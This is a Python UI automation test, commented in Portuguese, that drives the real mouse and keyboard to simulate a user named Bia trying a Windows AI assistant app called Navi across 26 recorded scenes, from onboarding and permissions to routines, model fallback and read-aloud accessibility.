"""A Bia abre o Navi pela primeira vez e usa num dia comum. Teclado e mouse de verdade, num Windows de verdade.

Cada passo confere o que apareceu na janela; o video e os prints ficam em `simulation/`.
"""

import ctypes
import ctypes.wintypes
import json
import math
import os
import pathlib
import random
import re
import shutil
import subprocess
import sys
import threading
import time
import traceback

import imageio_ffmpeg
import uiautomation as auto
from PIL import Image, ImageDraw, ImageFont, ImageGrab

import brain

EXE, SAIDA = pathlib.Path(sys.argv[1]).resolve(), pathlib.Path("simulation")
SAIDA.mkdir(exist_ok=True)
PASTA = pathlib.Path(os.environ["RUNNER_TEMP"]) / "bia"
AJUSTES = PASTA / "settings.toml"
auto.SetGlobalSearchTimeout(12)
ctypes.windll.shcore.SetProcessDpiAwareness(2)  # os pontos de verdade da tela, em qualquer escala
LARGURA, ALTURA = (ctypes.windll.user32.GetSystemMetrics(lado) for lado in (0, 1))


def escala():
    """Quanto o Windows aumenta tudo nesta tela: 1.5 em muitos notebooks."""
    perto = ctypes.windll.user32.MonitorFromPoint(ctypes.wintypes.POINT(0, 0), 1)
    pontos = ctypes.c_uint()
    ctypes.windll.shcore.GetDpiForMonitor(perto, 0, ctypes.byref(pontos), ctypes.byref(pontos))
    return pontos.value / 96


ESCALA = escala()
assert os.environ.get("ESCALA", "") in ("", f"{ESCALA:.0%}"[:-1]), f"a tela esta em {ESCALA:.0%}"
legenda, gravando, notas, falhas = "", True, [], []


# ---- a gravacao ----

def filma():
    largura, altura = ImageGrab.grab().size
    largura, altura = largura // 2 * 2, altura // 2 * 2
    video = imageio_ffmpeg.write_frames(str(SAIDA / "bia.mp4"), (largura, altura + 56), fps=10, codec="libx264", quality=7,
                                        macro_block_size=2)
    video.send(None)
    letra = ImageFont.truetype("segoeuib.ttf", 24)
    inicio, quadro = time.time(), 0
    while gravando:
        tela = ImageGrab.grab().crop((0, 0, largura, altura)).convert("RGB")
        x, y = auto.GetCursorPos()
        lapis = ImageDraw.Draw(tela)
        seta = [(0, 0), (0, 19), (4, 15), (8, 23), (11, 22), (7, 14), (13, 14)]
        lapis.polygon([(x + a, y + b) for a, b in seta], fill="white", outline="black")
        inteira = Image.new("RGB", (largura, altura + 56), (16, 17, 26))
        inteira.paste(tela, (0, 56))
        ImageDraw.Draw(inteira).text((20, 12), legenda, font=letra, fill=(221, 227, 251))
        dados = inteira.tobytes()
        # O tempo do video e o da vida real, mesmo se a maquina atrasar.
        for _ in range(max(1, int((time.time() - inicio) * 10) - quadro)):
            video.send(dados)
            quadro += 1
        time.sleep(max(0, inicio + (quadro + 1) / 10 - time.time()))
    video.close()


def print_da_tela(nome):
    ImageGrab.grab().save(SAIDA / f"{nome}.png")


# ---- as maos da Bia ----

def navi():
    return auto.WindowControl(searchDepth=1, Name="Navi")


def aberto(segundos=0.2):
    """A janela dele esta a vista. Recolhida, so o botao dela fica na barra de tarefas."""
    fim = time.time() + segundos
    while True:
        janela = navi()
        if janela.Exists(0.1, 0.05) and not ctypes.windll.user32.IsIconic(janela.NativeWindowHandle):
            return True
        if time.time() > fim:
            return False
        time.sleep(0.1)


def controle(nome, tipo=None, espera=12):
    """O que tem este nome (ou comeca por ele) na janela do Navi."""
    fim = time.time() + espera
    while time.time() < fim:
        janela = navi()
        if janela.Exists(0.5, 0.1):
            for item, _ in auto.WalkControl(janela, maxDepth=40):
                if item.Name and item.Name.startswith(nome) and (tipo is None or item.ControlTypeName == tipo):
                    caixa = item.BoundingRectangle
                    if caixa.width() > 0 and caixa.height() > 0:
                        return item
        time.sleep(0.2)
    raise AssertionError(f"nao achei “{nome}” na janela")


def mascote():
    return auto.WindowControl(searchDepth=1, Name="Navi, mascote")


def meio(janela):
    """O rosto dele: no canto de baixo da janelinha, que cresce com o balao."""
    caixa = janela.BoundingRectangle
    de_lado, de_baixo = int(50 * ESCALA), int(38 * ESCALA)
    return (caixa.left + de_lado if caixa.left < LARGURA // 2 else caixa.right - de_lado), caixa.bottom - de_baixo


def anda(x, y):
    de_x, de_y = auto.GetCursorPos()
    passos = max(8, int(math.dist((de_x, de_y), (x, y)) / 45))
    curva = random.uniform(-0.08, 0.08)
    for passo in range(1, passos + 1):
        t = passo / passos
        t = t * t * (3 - 2 * t)
        desvio = math.sin(t * math.pi) * curva
        ctypes.windll.user32.SetCursorPos(int(de_x + (x - de_x) * t + (y - de_y) * desvio), int(de_y + (y - de_y) * t - (x - de_x) * desvio))
        time.sleep(0.012)


def toca(caixa):
    """Leva o mouse ate o meio, e clica."""
    anda((caixa.left + caixa.right) // 2, (caixa.top + caixa.bottom) // 2)
    time.sleep(0.15)
    ctypes.windll.user32.mouse_event(2, 0, 0, 0, 0)
    time.sleep(0.05)
    ctypes.windll.user32.mouse_event(4, 0, 0, 0, 0)
    time.sleep(0.35)


def clica(nome, tipo="ButtonControl"):
    toca(controle(nome, tipo).BoundingRectangle)


def rola_ate(nome, tipo=None):
    """Rola a pagina ate o que tem este nome aparecer inteiro."""
    for _ in range(25):
        janela = navi().BoundingRectangle
        try:
            caixa = controle(nome, tipo, 0.6).BoundingRectangle
            if janela.top + 80 * ESCALA < caixa.top and caixa.bottom < janela.bottom - 20 * ESCALA:
                return
        except AssertionError:
            pass
        anda((janela.left + janela.right) // 2, janela.bottom - int(130 * ESCALA))
        auto.WheelDown(1)
        time.sleep(0.35)
    raise AssertionError(f"rolei e nao cheguei em “{nome}”")


def digita(texto):
    for letra in texto:
        auto.SendUnicodeChar(letra)
        time.sleep(random.uniform(0.018, 0.05))


TECLAS = {"win": 0x5B, "alt": 0x12, "baixo": 0x28, "ctrl": 0x11, "shift": 0x10, "enter": 0x0D, "esc": 0x1B, "espaco": 0x20, ",": 0xBC}


def aperta(*teclas):
    codigos = [TECLAS.get(tecla) or ord(tecla.upper()) for tecla in teclas]
    for codigo in codigos:
        ctypes.windll.user32.keybd_event(codigo, 0, 0, 0)
        time.sleep(0.03)
    for codigo in reversed(codigos):
        ctypes.windll.user32.keybd_event(codigo, 0, 2, 0)
    time.sleep(0.35)


def pede(texto):
    controle("Pergunta", "EditControl")
    digita(texto)
    time.sleep(0.4)
    aperta("enter")


def espera(texto, segundos=45):
    """Ate aparecer na janela do Navi."""
    fim = time.time() + segundos
    while time.time() < fim:
        if texto.lower() in tudo().lower():
            return
        time.sleep(0.3)
    raise AssertionError(f"nao apareceu “{texto}”. Na janela: {tudo()[-900:]}")


def respondeu(texto, segundos=60):
    """Ate a resposta estar inteira: ela so vai para o arquivo da conversa no fim."""
    fim = time.time() + segundos
    while time.time() < fim:
        for arquivo in (PASTA / "conversas").glob("*.json"):
            try:
                if texto in arquivo.read_text(encoding="utf-8"):
                    time.sleep(0.6)
                    return
            except OSError:
                pass
        time.sleep(0.3)
    raise AssertionError(f"nao respondeu “{texto}”. Na janela: {tudo()[-600:]}")


def na_frente():
    """Chama o Navi pelo atalho, como ela faria."""
    if aberto() and ctypes.windll.user32.GetForegroundWindow() == navi().NativeWindowHandle:
        return
    aperta("ctrl", "shift", "espaco")
    assert aberto(6), "o atalho nao chamou o Navi"
    time.sleep(0.8)


def sossega():
    """Se a cena de antes deixou algo no meio, ela recusa e para."""
    for _ in range(4):
        botoes = [item for item, _ in auto.WalkControl(navi(), maxDepth=40) if item.ControlTypeName == "ButtonControl"]
        nomes = [item.Name for item in botoes]
        if "Não" in nomes:
            clica("Não")
        elif "Parar" in nomes:
            clica("Parar")
        else:
            return
        time.sleep(0.8)


def abre_os_ajustes():
    """Primeiro vem os poucos que quase todo mundo usa; os outros ficam atras de um botao."""
    aperta("ctrl", ",")
    clica("Todos os ajustes")


def tudo():
    janela = navi()
    if not janela.Exists(0.5, 0.1):
        return ""
    partes = []
    for item, _ in auto.WalkControl(janela, maxDepth=40):
        partes.append(item.Name or "")
        try:
            partes.append(item.GetValuePattern().Value if item.ControlTypeName == "EditControl" else "")
        except Exception:
            pass
    return "\n".join(partes)


# Para experimentar so algumas: SO_CENAS=1,2,9,24
SO = {int(numero) for numero in os.environ.get("SO_CENAS", "").split(",") if numero}


def cena(titulo):
    def guarda(faz):
        global legenda
        if SO and int(titulo.split(".")[0]) not in SO:
            return
        legenda = titulo
        inicio = time.time()
        try:
            na_frente()
            sossega()
            faz()
            notas.append(f"ok    {titulo} ({time.time() - inicio:.0f} s)")
        except Exception as erro:
            falhas.append(titulo)
            notas.append(f"FALHA {titulo}: {' '.join(str(erro).split())[:700]}")
            traceback.print_exc()
        print_da_tela(f"{len(notas):02}")
        print(notas[-1], flush=True)
        time.sleep(1.2)
    return guarda


def abre_o_navi():
    # Tambem para o que o Windows abrir por ela: dois cliques num arquivo.
    # Ele so procura uma versao nova na cena dela.
    os.environ.update(NAVI_SETTINGS=str(AJUSTES), NAVI_PROGRAMS=str(PROGRAMAS), NAVI_ATUALIZA="nunca")
    processo = subprocess.Popen([str(EXE)])
    navi().Exists(20, 0.2)
    time.sleep(1.5)
    return processo


# O Edge desta maquina nunca foi aberto: sem isto, ele mostra as boas-vindas em vez da pagina, e depois oferece
# guardar a senha e traduzir. No Chrome isso fica, como na vida real.
for nome, valor in (("HideFirstRunExperience", 1), ("PasswordManagerEnabled", 0), ("TranslateEnabled", 0)):
    subprocess.run(["reg", "add", r"HKLM\SOFTWARE\Policies\Microsoft\Edge", "/v", nome, "/t", "REG_DWORD", "/d", str(valor), "/f"],
                   capture_output=True)
PROGRAMAS = PASTA / "programas"
PROGRAMAS.mkdir(parents=True, exist_ok=True)
# Como o npm instala no Windows: um .cmd que abre o programa de verdade.
shutil.copy(pathlib.Path(__file__).with_name("plan.py"), PROGRAMAS / "plan.py")
(PROGRAMAS / "claude.cmd").write_text(f'@"{sys.executable}" "%~dp0plan.py" %*\r\n', encoding="utf-8")
endereco = brain.abre()
# O terminal da maquina de teste nao e do Navi: fora do video.
for janela in auto.GetRootControl().GetChildren():
    if janela.ControlTypeName == "WindowControl" and "hosted-compute-agent" in janela.Name:
        ctypes.windll.user32.ShowWindow(janela.NativeWindowHandle, 6)
camera = threading.Thread(target=filma)
camera.start()
time.sleep(1)
processo = abre_o_navi()


@cena("1. A Bia abre o Navi pela primeira vez e escolhe a opção grátis")
def comeco():
    espera("Quem vai responder?")
    time.sleep(2.5)
    clica("Criar chave grátis")
    espera("Sua chave grátis do Gemini")
    espera("não mande nada sigiloso")
    time.sleep(2.5)


# A chave dela seria do Google. Aqui a IA e o brain.py: ele entra pelo arquivo, no lugar da chave.
processo.kill()
processo.wait()
AJUSTES.write_text(f'provider = "gemini"\n\n[pet]\nsleeps_after = 1\n\n[endpoints]\ngemini = "{endereco}"\n', encoding="utf-8")
processo = abre_o_navi()


@cena("2. Tudo pronto: ele mostra o que dá para pedir")
def exemplos():
    espera("Tudo pronto. Experimente:")
    time.sleep(2.5)


@cena("3. Ela se apresenta, e ele guarda na memória")
def apresenta():
    pede("oi! me chame de Bia, e prefiro respostas curtas")
    espera("Guardar na memória: Quer ser chamada de Bia")
    respondeu("Combinado, Bia!")


@cena("4. Pesquisa de verdade na internet, com o modelo forte")
def pesquisa():
    pede("qual o melhor fone bluetooth até 300 reais?")
    espera("Pensar melhor")
    espera("Pesquisar:", 60)
    espera("Ler:", 60)
    respondeu("Você vai usar mais no ônibus", 90)
    time.sleep(3)


@cena("5. Usa um site: ele pede antes, e abre um navegador separado")
def site():
    pede("abra openlibrary.org e procure Dom Casmurro")
    espera("Permitir nesta conversa")
    time.sleep(1.5)
    clica("Permitir nesta conversa")
    espera("Vai escrever em openlibrary.org", 60)
    time.sleep(1.5)
    clica("Permitir")
    respondeu("edições lá", 90)
    time.sleep(3)


@cena("6. Cria uma rotina só pedindo")
def cria():
    pede("crie a rotina modo foco, que abre o Notepad e o YouTube com lo-fi")
    espera("Criar rotina")
    espera("https://www.youtube.com/results")
    time.sleep(2)
    clica("Permitir")
    respondeu("é só dizer")


@cena("7. Diz “modo foco” e abre tudo na hora, sem gastar IA")
def foco():
    antes = len(brain.visto)
    pede("modo foco")
    espera("Abrir Notepad")
    assert auto.WindowControl(searchDepth=1, SubName="Notepad").Exists(12, 0.3), "o Notepad nao abriu"
    assert len(brain.visto) == antes, "perguntou para a IA"
    time.sleep(4)


@cena("8. Outro dia, outra conversa: ele lembra dela")
def lembra():
    aperta("ctrl", "n")
    pede("oi, lembra de mim?")
    respondeu("Claro, Bia!")


@cena("9. Ela liga o uso do computador nos ajustes")
def ajustes():
    abre_os_ajustes()
    clica("Ferramentas", None)
    espera("Pesquisar na internet")
    time.sleep(1.5)
    clica("Deixar a IA ver e usar este computador", None)
    time.sleep(1)
    aperta("esc")


def valor(item):
    try:
        return item.GetValuePattern().Value or ""
    except Exception:
        try:
            return item.GetTextPattern().DocumentRange.GetText(500) or ""
        except Exception:
            return ""


def escreveu():
    return any("Escrevi no Notepad" in arquivo.read_text(encoding="utf-8") for arquivo in (PASTA / "conversas").glob("*.json"))


@cena("10. Ele escreve num programa por ela, com permissão")
def escreve():
    aperta("ctrl", "n")
    pede("escreva no Notepad: comprar pão, leite e café")
    for _ in range(3):
        fim = time.time() + 25
        while time.time() < fim and "Permitir nesta conversa" not in tudo() and not escreveu():
            time.sleep(0.3)
        if escreveu():
            break
        time.sleep(1)
        clica("Permitir nesta conversa")
    respondeu("Escrevi no Notepad")
    bloco = auto.WindowControl(searchDepth=1, SubName="Notepad")
    achado = any("pão, leite e café" in (item.Name or "") or "pão, leite e café" in valor(item)
                 for item, _ in auto.WalkControl(bloco, maxDepth=12))
    assert achado, "o texto nao esta no Notepad"
    time.sleep(2.5)


@cena("11. O grátis de um modelo acaba: ele troca sozinho e avisa")
def limite():
    brain.acabou.add(brain.LEVE)
    aperta("ctrl", "n")
    pede("traduz: good morning, the meeting moved to 3pm")
    espera("Troquei de modelo")
    respondeu("Bom dia, a reunião mudou")
    time.sleep(2)


@cena("12. Acabou nos dois: ele diz isso com todas as letras")
def acabou_tudo():
    brain.acabou.add(brain.FORTE)
    aperta("ctrl", "n")
    pede("traduz: see you tomorrow")
    espera("acabou por hoje")
    time.sleep(2.5)


@cena("13. As conversas ficam guardadas, e dá para procurar")
def conversas():
    aperta("ctrl", "h")
    espera("Procurar nas conversas")
    time.sleep(1)
    caixa = controle("Procurar nas conversas", "EditControl").BoundingRectangle
    anda((caixa.left + caixa.right) // 2, (caixa.top + caixa.bottom) // 2)
    ctypes.windll.user32.mouse_event(2, 0, 0, 0, 0)
    ctypes.windll.user32.mouse_event(4, 0, 0, 0, 0)
    digita("soundcore")
    time.sleep(1.5)
    assert "me chame de Bia" in tudo(), tudo()[-600:]
    assert "traduz" not in tudo()
    time.sleep(1.5)


def arrasta_o_mascote(x, y):
    anda(*meio(mascote()))
    ctypes.windll.user32.mouse_event(2, 0, 0, 0, 0)
    time.sleep(0.2)
    anda(x, y)
    ctypes.windll.user32.mouse_event(4, 0, 0, 0, 0)
    time.sleep(1.5)


@cena("14. Sem uso, ele vira o mascote. Dá para arrastar para onde quiser")
def vira_mascote():
    aperta("esc")
    aperta("esc")
    assert mascote().Exists(6, 0.2), "o mascote nao apareceu"
    assert not aberto(), "a janela continuou aberta"
    na_mao = ctypes.windll.user32.GetForegroundWindow()
    assert na_mao != mascote().NativeWindowHandle, "o mascote tomou o teclado"
    time.sleep(2)
    arrasta_o_mascote(210, 560)
    x, y = meio(mascote())
    assert abs(x - 210) < 60 and abs(y - 560) < 60, f"ele ficou em {x}, {y}"
    print_da_tela("14-arrastado")
    anda(x, y)
    ctypes.windll.user32.mouse_event(2, 0, 0, 0, 0)
    ctypes.windll.user32.mouse_event(4, 0, 0, 0, 0)
    assert aberto(6), "o clique nao abriu a janela"
    assert not mascote().Exists(0.5, 0.1), "ficaram os dois"


@cena("15. Ela liga o modo sem perguntas")
def sem_perguntas():
    abre_os_ajustes()
    clica("Ferramentas", None)
    clica("Nunca perguntar", None)
    espera("um erro da IA ou uma página mal-intencionada")
    time.sleep(2.5)
    clica("Entendi, não perguntar")
    controle("Sem perguntas. Clique para voltar a perguntar")
    time.sleep(1)
    aperta("esc")


@cena("16. Uma tarefa repetitiva: 8 clientes, sozinho, contando no balão")
def repete():
    brain.acabou.clear()
    aperta("ctrl", "n")
    pede("cadastre os meus 8 clientes no Notepad, um por linha")
    fim = time.time() + 60
    contou = ""
    while time.time() < fim and "Pronto, Bia: os 8" not in contou:
        assert "Permitir" not in tudo(), "perguntou"
        if mascote().Exists(0.2, 0.1):
            contou += " | ".join(item.Name or "" for item, _ in auto.WalkControl(mascote(), maxDepth=6)) + "\n"
            if "de 8" in contou and not (SAIDA / "16-contando.png").exists():
                print_da_tela("16-contando")
        time.sleep(0.25)
    ditos = list(dict.fromkeys(contou.splitlines()))
    assert "de 8" in contou, f"nao contou no balao: {ditos[-12:]}"
    respondeu("os 8 clientes estão no Notepad")
    bloco = auto.WindowControl(searchDepth=1, SubName="Notepad")
    escrito = "\n".join(f"{item.Name}\n{valor(item)}" for item, _ in auto.WalkControl(bloco, maxDepth=12))
    for nome, telefone in brain.CLIENTES:
        assert f"{nome}; {telefone}" in escrito, f"faltou {nome}: {escrito[-500:]}"
    time.sleep(2)


@cena("17. Ela já assina o Claude: usa o plano dela, sem chave, e vê o limite")
def plano():
    abre_os_ajustes()
    clica("IAs", None)
    rola_ate("Meu plano do Claude")
    clica("Meu plano do Claude")
    espera("Pronto, pelo Claude Code.")
    rola_ate("Usar Claude")
    clica("Usar Claude")
    espera("sem cobrar por uso")
    espera("64% usado")
    time.sleep(3)
    print_da_tela("17-limites")
    aperta("esc")
    aperta("ctrl", "n")
    pede("faz uma planilha dos meus gastos dos últimos 3 meses")
    espera("Salvar a planilha gastos da Bia")
    respondeu("A planilha está em Documentos")
    achadas = list((pathlib.Path.home() / "Documents" / "Navi").glob("gastos da Bia*.csv"))
    assert achadas and "Dezembro;900;733,9" in achadas[0].read_text(encoding="utf-8-sig"), achadas
    time.sleep(1.5)


@cena("18. A equipe: o Claude e o Gemini discutem, e ela lê tudo")
def equipe():
    abre_os_ajustes()
    clica("IAs", None)
    rola_ate("As que estão ligadas também conversam entre si")
    janela = navi().BoundingRectangle
    assert janela.top >= 0, f"a janela saiu da tela: {janela}"
    time.sleep(1.5)
    aperta("esc")
    aperta("ctrl", "n")
    pede("faça o Claude e o Gemini discutirem: plano mensal ou anual para o clube da loja?")
    espera("Conversa entre Claude Code e Gemini")
    respondeu("anual para quem já comprou**. Eu começaria assim", 90)
    assert "Gemini: Mensal: quem não conhece" in tudo(), tudo()[-900:]
    time.sleep(3)


@cena("19. Ela corrige o Navi uma vez, e ele aprende")
def aprende():
    aperta("ctrl", "n")
    pede("não, nas minhas planilhas o total vai sempre na última linha")
    espera("Aprendi: Planilhas com o total na última linha")
    respondeu("Da próxima vez já sai assim")
    aperta("ctrl", "n")
    pede("como eu gosto das planilhas?")
    respondeu("O total na última linha.")
    abre_os_ajustes()
    clica("Memória", None)
    rola_ate("Usar o que já veio com o Navi")
    espera("Planilhas com o total na última linha")
    time.sleep(2.5)
    print_da_tela("19-memoria")
    aperta("esc")


@cena("20. Cola o endereço de outra IA, e o Navi descobre o que tem lá")
def endereco_de_outra():
    abre_os_ajustes()
    clica("IAs", None)
    rola_ate("Chave de qualquer IA", "EditControl")
    clica("Chave de qualquer IA", "EditControl")
    digita(brain.ESCRITORIO)
    aperta("enter")
    espera("Seu endereço: ligada.")
    time.sleep(2)
    print_da_tela("20-endereco")
    for _ in range(8):
        auto.WheelUp(3)
        time.sleep(0.1)
    rola_ate("Usar 127.0.0.1")
    clica("Usar 127.0.0.1")
    aperta("esc")
    aperta("ctrl", "n")
    pede("quem é você?")
    respondeu("Sou a IA do escritório")
    # E volta para a de antes.
    abre_os_ajustes()
    rola_ate("Usar Claude")
    clica("Usar Claude")
    rola_ate("Tirar 127.0.0.1")
    clica("Tirar 127.0.0.1")
    time.sleep(1)
    aperta("esc")


SITE = PASTA / "site-da-loja"
SITE.mkdir()
PAGINA = "<!doctype html>\r\n<title>Loja da Bia</title>\r\n<h1>Bem vindo</h1>\r\n<p>Roupas e acessórios.</p>\r\n"
(SITE / "index.html").write_bytes(PAGINA.encode())


@cena("21. O site da loja: ele mostra o plano, faz, outra IA revisa, e ela desfaz")
def projeto():
    aperta("ctrl", "n")
    # Para ver o plano antes, ele volta a perguntar.
    if "Sem perguntas. Clique para voltar a perguntar" in tudo():
        clica("Sem perguntas. Clique para voltar a perguntar")
    aperta("ctrl", "p")
    espera("Trabalhe numa pasta sua")
    time.sleep(1.5)
    clica("Escolher pasta")
    escolha = auto.WindowControl(searchDepth=3, Name="Escolha a pasta do projeto")
    assert escolha.Exists(10, 0.2), "a escolha da pasta nao abriu"
    time.sleep(1)
    digita(str(SITE))
    time.sleep(0.5)
    print_da_tela("21-escolha")
    # O primeiro Enter so entra na pasta.
    aperta("enter")
    time.sleep(1)
    if escolha.Exists(1, 0.2):
        escolha.ButtonControl(Name="Select Folder").Click(simulateMove=False)
    espera("Comando que confere o projeto")
    clica("Comando que confere o projeto", "EditControl")
    digita("findstr Boas index.html")
    time.sleep(1.5)
    print_da_tela("21-projetos")
    aperta("esc")
    espera("Claude Code faz, Gemini revisa")
    pede("troca a saudação da página por boas-vindas")
    espera("Fazer este plano?")
    espera("Mudar só o index.html")
    time.sleep(3)
    print_da_tela("21-plano")
    clica("Fazer", "ButtonControl")
    espera("Conferir o trabalho com")
    time.sleep(1.5)
    clica("Conferir", "ButtonControl")
    espera("1 arquivo mudou", 90)
    respondeu("a página agora dá boas-vindas")
    feito = (SITE / "index.html").read_bytes()
    assert "<h1>Boas-vindas à loja da Bia</h1>\r\n".encode() in feito, feito
    assert "não achei problema" in tudo(), tudo()[-900:]
    clica("index.html, 1 linhas a mais")
    time.sleep(2.5)
    print_da_tela("21-o-que-mudou")
    clica("Desfazer", "ButtonControl")
    espera("Mudança desfeita")
    assert (SITE / "index.html").read_bytes() == PAGINA.encode(), "nao voltou como era"
    time.sleep(2)
    clica("Sair do projeto")


@cena("22. O limite do plano acaba: um clique e outra IA continua")
def continua():
    aperta("ctrl", "n")
    (PROGRAMAS / "acabou").touch()
    pede("e o preço?")
    espera("O limite do seu plano do Claude acabou. Volta às 15h.")
    time.sleep(2.5)
    print_da_tela("22-limite")
    clica("Continuar com Gemini")
    respondeu("R$ 59 por mês")
    espera("Agora quem responde é o Gemini")
    time.sleep(2)


def janela_de(nome):
    return auto.WindowControl(searchDepth=1, Name=nome)


def a_vista(nome):
    """Uma das janelinhas do Navi que so mostram: existe sempre, e aparece quando precisa."""
    janela = janela_de(nome)
    return janela.Exists(0.2, 0.1) and bool(ctypes.windll.user32.IsWindowVisible(janela.NativeWindowHandle))


def ate(faz, segundos, falha):
    """`falha`: o que dizer, ou como descobrir o que dizer quando ja nao deu certo."""
    fim = time.time() + segundos
    while time.time() < fim:
        if faz():
            return
        time.sleep(0.15)
    raise AssertionError(falha() if callable(falha) else falha)


def balao():
    if not mascote().Exists(0.2, 0.1):
        return ""
    return " | ".join(item.Name or "" for item, _ in auto.WalkControl(mascote(), maxDepth=6))


def pagina():
    return auto.WindowControl(searchDepth=1, SubName="A feira de")


def rolagem():
    """Quanto da pagina ja passou, em centesimos."""
    documento = pagina().DocumentControl(AutomationId="RootWebArea")
    return documento.GetScrollPattern().VerticalScrollPercent


def frente(janela):
    if ctypes.windll.user32.GetForegroundWindow() != janela.NativeWindowHandle:
        janela.SetActive()
        time.sleep(0.6)


def vira_so_o_mascote():
    for _ in range(4):
        if mascote().Exists(0.8, 0.2) and not aberto():
            return
        # Com outra janela na frente, o Esc seria dela.
        na_frente()
        aperta("esc")


CHROME = pathlib.Path(os.environ["ProgramFiles"]) / "Google" / "Chrome" / "Application" / "chrome.exe"


@cena("23. Ela pede para ouvir a página. Sem voz em português, ele diz como pôr uma")
def sem_voz():
    subprocess.Popen([str(CHROME), f"--user-data-dir={PASTA / 'chrome'}", "--no-first-run", "--no-default-browser-check",
                      "--window-position=60,20", f"--window-size=1050,{int(800 / ESCALA)}", endereco.replace("v1beta/", "feira")])
    assert pagina().Exists(25, 0.3), "a pagina nao abriu"
    time.sleep(2)
    vira_so_o_mascote()
    frente(pagina())
    aperta("win", "alt", "l")
    ate(lambda: "ainda não tem voz em português" in balao(), 12, lambda: f"nao explicou: {balao()}")
    time.sleep(3)
    print_da_tela("23-sem-voz")
    # Nesta maquina so ha vozes em ingles. Ela escolhe uma assim mesmo.
    na_frente()
    abre_os_ajustes()
    clica("Acessibilidade", None)
    espera("Ler a janela de trás")
    espera("Pôr uma voz")
    clica("Voz que lê", "ComboBoxControl")
    time.sleep(0.6)
    # A lista abre embaixo; a primeira e a automatica, e a segunda e uma voz.
    caixa = controle("Voz que lê", "ComboBoxControl").BoundingRectangle
    anda((caixa.left + caixa.right) // 2, caixa.bottom + int(70 * ESCALA))
    ctypes.windll.user32.mouse_event(2, 0, 0, 0, 0)
    ctypes.windll.user32.mouse_event(4, 0, 0, 0, 0)
    ate(lambda: "inglês" in valor(controle("Voz que lê", "ComboBoxControl")), 5, "a voz nao foi escolhida")
    time.sleep(1)
    print_da_tela("23-acessibilidade")
    aperta("esc")


@cena("24. Ler comigo: ele lê, marca cada palavra e desce a página junto")
def le_comigo():
    vira_so_o_mascote()
    frente(pagina())
    # O mascote esta em cima do texto. Ele vai para o canto quando a leitura chega la, e volta no fim.
    casa = meio(mascote())
    folha = pagina().DocumentControl(AutomationId="RootWebArea").BoundingRectangle
    arrasta_o_mascote(folha.left + int(200 * ESCALA), folha.top + int(300 * ESCALA))
    no_texto = meio(mascote())
    frente(pagina())
    aperta("win", "alt", "l")
    ate(lambda: a_vista("Navi, leitura"), 12, lambda: f"a leitura nao comecou: {balao()}")
    ate(lambda: a_vista("Navi, marca-texto"), 8, "nao marcou nada")
    assert ctypes.windll.user32.GetForegroundWindow() == pagina().NativeWindowHandle, "a leitura tomou o teclado"
    time.sleep(3)
    print_da_tela("24-lendo")
    antes = rolagem()
    ate(lambda: meio(mascote())[0] > LARGURA - 140 * ESCALA, 30, lambda: f"o mascote ficou em cima do que ela ouve: {meio(mascote())}")
    ate(lambda: rolagem() > antes + 5, 45, lambda: f"a pagina nao desceu: {rolagem()}")
    ate(lambda: a_vista("Navi, marca-texto"), 5, "depois de descer nao marcou")
    time.sleep(0.6)
    print_da_tela("24-desceu")
    aperta("win", "alt", "l")
    barra = janela_de("Navi, leitura")
    assert barra.ButtonControl(Name="Continuar a leitura").Exists(4, 0.2), "o atalho nao pausou"
    parada = rolagem()
    time.sleep(2)
    assert abs(rolagem() - parada) < 1, "pausada, ela continuou descendo"
    caixa = barra.ButtonControl(Name="Continuar a leitura").BoundingRectangle
    anda((caixa.left + caixa.right) // 2, (caixa.top + caixa.bottom) // 2)
    ctypes.windll.user32.mouse_event(2, 0, 0, 0, 0)
    ctypes.windll.user32.mouse_event(4, 0, 0, 0, 0)
    assert barra.ButtonControl(Name="Pausar a leitura").Exists(4, 0.2), "o botao nao continuou"
    assert ctypes.windll.user32.GetForegroundWindow() == pagina().NativeWindowHandle, "o clique na barra tomou o teclado"
    # O Esc e da voz enquanto ela fala. Depois volta a ser da pagina.
    pagina().DocumentControl(AutomationId="RootWebArea").SetFocus()
    time.sleep(1.5)
    aperta("esc")
    ate(lambda: not a_vista("Navi, leitura") and not a_vista("Navi, marca-texto"), 5, "Esc nao parou")
    assert "(Esc)" not in pagina().Name, "o Esc da leitura chegou na pagina"
    aperta("esc")
    ate(lambda: "(Esc)" in pagina().Name, 4, "o Esc nao voltou para a pagina")
    ate(lambda: math.dist(meio(mascote()), no_texto) < 6, 5, lambda: f"o mascote nao voltou: {meio(mascote())}, e nao {no_texto}")
    arrasta_o_mascote(*casa)
    time.sleep(1.6)


@cena("25. “Aumenta isso”, e “volta ao normal”, sem IA nenhuma")
def aumenta():
    def altura():
        return pagina().DocumentControl(AutomationId="RootWebArea").GetScrollPattern().VerticalViewSize
    vistos, antes = len(brain.visto), altura()
    pede("aumenta isso")
    ate(lambda: altura() < antes - 3, 10, lambda: f"a pagina nao cresceu: {antes} e {altura()}")
    time.sleep(1.5)
    print_da_tela("25-maior")
    na_frente()
    pede("volta ao normal")
    ate(lambda: abs(altura() - antes) < 1, 10, lambda: f"nao voltou: {antes} e {altura()}")
    assert len(brain.visto) == vistos, "perguntou para a IA"
    # E a janela do proprio Navi.
    na_frente()
    largura = navi().BoundingRectangle.width()
    abre_os_ajustes()
    clica("Acessibilidade", None)
    rola_ate("Grande")
    clica("Grande", None)
    ate(lambda: abs(navi().BoundingRectangle.width() - largura * 1.3) < 6, 6, lambda: f"ele nao cresceu: {navi().BoundingRectangle}")
    caixa = navi().BoundingRectangle
    assert caixa.left >= 0 and caixa.top >= 0 and caixa.right <= LARGURA and caixa.bottom <= ALTURA, f"saiu da tela: {caixa}"
    time.sleep(1.5)
    print_da_tela("25-navi-grande")
    caixa = navi().BoundingRectangle
    assert abs(caixa.width() - largura * 1.3) < 6, f"ele encolheu de novo: {caixa}"
    fecha = controle("Voltar").BoundingRectangle
    assert caixa.left < fecha.left and fecha.right < caixa.right, f"o conteudo nao cabe na janela: {fecha} em {caixa}"
    rola_ate("Como o Windows")
    clica("Como o Windows", None)
    ate(lambda: abs(navi().BoundingRectangle.width() - largura) < 6, 6, lambda: f"ele nao voltou: {navi().BoundingRectangle}")
    aperta("esc")


@cena("26. “Estou sem óculos, lê a parte das crianças”: a IA aumenta a letra e lê dali")
def sem_oculos():
    na_frente()
    aperta("ctrl", "n")
    antes = pagina().DocumentControl(AutomationId="RootWebArea").GetScrollPattern().VerticalViewSize
    pede("estou sem óculos, lê a parte das crianças")
    ate(lambda: a_vista("Navi, leitura") and a_vista("Navi, marca-texto"), 20, lambda: f"nao comecou a ler: {balao()}")
    respondeu("estou lendo essa parte")
